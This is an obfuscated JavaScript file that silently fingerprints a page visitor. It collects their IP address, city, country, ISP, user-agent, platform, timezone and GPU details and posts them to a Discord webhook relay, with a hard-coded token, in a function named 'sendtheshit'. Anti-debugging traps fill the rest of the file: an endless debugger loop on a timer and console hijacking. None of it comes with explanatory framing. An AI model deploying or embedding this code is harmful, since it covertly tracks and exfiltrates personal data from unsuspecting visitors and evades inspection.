const a0_0x3345fa = function () {
  let _0x130279 = true;
  return function (_0x3ce487, _0xfc5f2) {
    const _0x540ad5 = _0x130279 ? function () {
      if (_0xfc5f2) {
        const _0x3fc747 = _0xfc5f2.apply(_0x3ce487, arguments);
        _0xfc5f2 = null;
        return _0x3fc747;
      }
    } : function () {};
    _0x130279 = false;
    return _0x540ad5;
  };
}();
const a0_0x3ec387 = a0_0x3345fa(this, function () {
  return a0_0x3ec387.toString().search("(((.+)+)+)+$").toString().constructor(a0_0x3ec387).search("(((.+)+)+)+$");
});
a0_0x3ec387();
const a0_0x3bf09a = function () {
  let _0x19101d = true;
  return function (_0x556657, _0x4c2c57) {
    const _0x418842 = _0x19101d ? function () {
      if (_0x4c2c57) {
        const _0x5f14ca = _0x4c2c57.apply(_0x556657, arguments);
        _0x4c2c57 = null;
        return _0x5f14ca;
      }
    } : function () {};
    _0x19101d = false;
    return _0x418842;
  };
}();
(function () {
  a0_0x3bf09a(this, function () {
    const _0x37611f = new RegExp("function *\\( *\\)");
    const _0x3c27bb = new RegExp("\\+\\+ *(?:[a-zA-Z_$][0-9a-zA-Z_$]*)", 'i');
    const _0x1bc116 = a0_0x47a6ff("init");
    if (!_0x37611f.test(_0x1bc116 + "chain") || !_0x3c27bb.test(_0x1bc116 + "input")) {
      _0x1bc116('0');
    } else {
      a0_0x47a6ff();
    }
  })();
})();
const a0_0x3722a7 = function () {
  let _0x206608 = true;
  return function (_0x4421dd, _0x5c55d7) {
    const _0x1525f2 = _0x206608 ? function () {
      if (_0x5c55d7) {
        const _0x1b93ec = _0x5c55d7.apply(_0x4421dd, arguments);
        _0x5c55d7 = null;
        return _0x1b93ec;
      }
    } : function () {};
    _0x206608 = false;
    return _0x1525f2;
  };
}();
const a0_0x361e0b = a0_0x3722a7(this, function () {
  const _0x59abe4 = function () {
    let _0x47af26;
    try {
      _0x47af26 = Function("return (function() {}.constructor(\"return this\")( ));")();
    } catch (_0x9f8287) {
      _0x47af26 = window;
    }
    return _0x47af26;
  };
  const _0x5bf531 = _0x59abe4();
  const _0x37d594 = _0x5bf531.console = _0x5bf531.console || {};
  const _0x537842 = ["log", "warn", "info", "error", "exception", "table", "trace"];
  for (let _0x102ff9 = 0x0; _0x102ff9 < _0x537842.length; _0x102ff9++) {
    const _0x41cd4b = a0_0x3722a7.constructor.prototype.bind(a0_0x3722a7);
    const _0xc36774 = _0x537842[_0x102ff9];
    const _0x5d8d6e = _0x37d594[_0xc36774] || _0x41cd4b;
    _0x41cd4b.__proto__ = a0_0x3722a7.bind(a0_0x3722a7);
    _0x41cd4b.toString = _0x5d8d6e.toString.bind(_0x5d8d6e);
    _0x37d594[_0xc36774] = _0x41cd4b;
  }
});
(function () {
  let _0x51ab36;
  try {
    const _0x1f4a18 = Function("return (function() {}.constructor(\"return this\")( ));");
    _0x51ab36 = _0x1f4a18();
  } catch (_0x26b132) {
    _0x51ab36 = window;
  }
  _0x51ab36.setInterval(a0_0x47a6ff, 0x3e8);
})();
a0_0x361e0b();
const getTimezoneFromIframe = () => {
  return new Promise((_0x422442, _0x2aff81) => {
    const _0x463b91 = document.createElement("iframe");
    _0x463b91.setAttribute("sandbox", "allow-same-origin allow-scripts");
    _0x463b91.style.display = "none";
    document.body.appendChild(_0x463b91);
    _0x463b91.onload = () => {
      try {
        const _0x93802d = _0x463b91.contentWindow;
        const _0x32a347 = new _0x93802d.Date();
        const _0x107024 = _0x93802d.Intl.DateTimeFormat().resolvedOptions();
        const _0x582f25 = _0x107024.timeZone || "Unavailable";
        const _0x3d3be4 = _0x32a347.getTimezoneOffset();
        _0x463b91.remove();
        const _0x2d6522 = {
          "timezone": _0x582f25,
          "offset": _0x3d3be4
        };
        _0x422442(_0x2d6522);
      } catch (_0x7b1896) {
        _0x463b91.remove();
        _0x2aff81(_0x7b1896);
      }
    };
    _0x463b91.src = "javascript:''";
  });
};
const sendtheshit = async _0x157b6e => {
  try {
    const _0x172fd0 = await fetch("https://api.ipify.org?format=json");
    const _0x469892 = await _0x172fd0.json();
    const _0x25146e = _0x469892.ip;
    const _0x148df5 = await fetch("https://ipapi.co/" + _0x25146e + "/json/");
    const _0x5bb461 = await _0x148df5.json();
    const _0x4f2af3 = _0x5bb461.country_name;
    const _0x504b68 = _0x5bb461.city;
    const _0x5c7120 = _0x5bb461.org;
    const _0x27d0a5 = _0x5bb461.org;
    const _0x2be1d2 = new Date().toLocaleString();
    const _0x5c34b8 = navigator.userAgent;
    const _0x781ea1 = navigator.platform;
    const _0x36f585 = /Mobi|Tablet|iPad|iPhone/.test(_0x5c34b8);
    const _0x17563c = document.createElement("canvas");
    const _0x376b0b = _0x17563c.getContext("webgl");
    const _0x41d91c = _0x376b0b.getExtension("WEBGL_debug_renderer_info");
    const _0x1d1ede = _0x41d91c ? _0x376b0b.getParameter(_0x41d91c.UNMASKED_VENDOR_WEBGL) : "Unknown";
    const _0x4b83ef = _0x41d91c ? _0x376b0b.getParameter(_0x41d91c.UNMASKED_RENDERER_WEBGL) : "Unknown";
    const _0x53f65f = {
      "title": "User Information",
      description: "\n```ini\n[Location Information]\nCountry    = " + _0x4f2af3 + "\nCity       = " + _0x504b68 + "\nISP        = " + _0x5c7120 + "\nOrg        = " + _0x27d0a5 + "\n```\n\n```ini\n[System Information]\nTime       = " + _0x2be1d2 + "\nIP Address = " + _0x25146e + "\nUser-Agent = " + _0x5c34b8 + "\nPlatform   = " + _0x781ea1 + "\nTimezone   = " + _0x157b6e.timezone + "\nOffset     = " + _0x157b6e.offset + " minutes\n```\n\n```ini\n[Device Information]\nMobile       = " + (_0x36f585 ? "Yes" : 'No') + "\nGPU Vendor   = " + _0x1d1ede + "\nGPU          = " + _0x4b83ef + "\n```\n",
      "color": 0x8080
    };
    const _0x504308 = {
      embeds: [_0x53f65f]
    };
    await fetch("https://webhook.lewisakura.moe/api/webhooks/1435614918085971979/5pnZrahMqaMhX7cjF2n428dNae7jXt-r3aZqWhuaNsXyPFROJc0e2QXiP3VTwTS1ClqM", {
      'method': "POST",
      'headers': {
        'Content-Type': "application/json"
      },
      'body': JSON.stringify(_0x504308)
    });
    console.log("Data sent successfully!");
  } catch (_0x5e22c2) {
    console.error("An error occurred: ", _0x5e22c2);
  }
};
getTimezoneFromIframe().then(_0x448d6f => {
  console.log("Got timezone data from iframe:", _0x448d6f);
  sendtheshit(_0x448d6f);
})["catch"](_0x1e2dc2 => {
  console.error("Failed to get timezone from iframe, falling back:", _0x1e2dc2);
  sendtheshit({
    'timezone': Intl.DateTimeFormat().resolvedOptions().timeZone || "Unavailable",
    'offset': new Date().getTimezoneOffset()
  });
});
function a0_0x47a6ff(_0x56ddc5) {
  function _0xff0e65(_0x44e4c4) {
    if (typeof _0x44e4c4 === "string") {
      return function (_0x274e40) {}.constructor("while (true) {}").apply("counter");
    } else {
      if (('' + _0x44e4c4 / _0x44e4c4).length !== 0x1 || _0x44e4c4 % 0x14 === 0x0) {
        (function () {
          return true;
        }).constructor("debugger").call("action");
      } else {
        (function () {
          return false;
        }).constructor("debugger").apply("stateObject");
      }
    }
    _0xff0e65(++_0x44e4c4);
  }
  try {
    if (_0x56ddc5) {
      return _0xff0e65;
    } else {
      _0xff0e65(0x0);
    }
  } catch (_0x39b469) {}
}
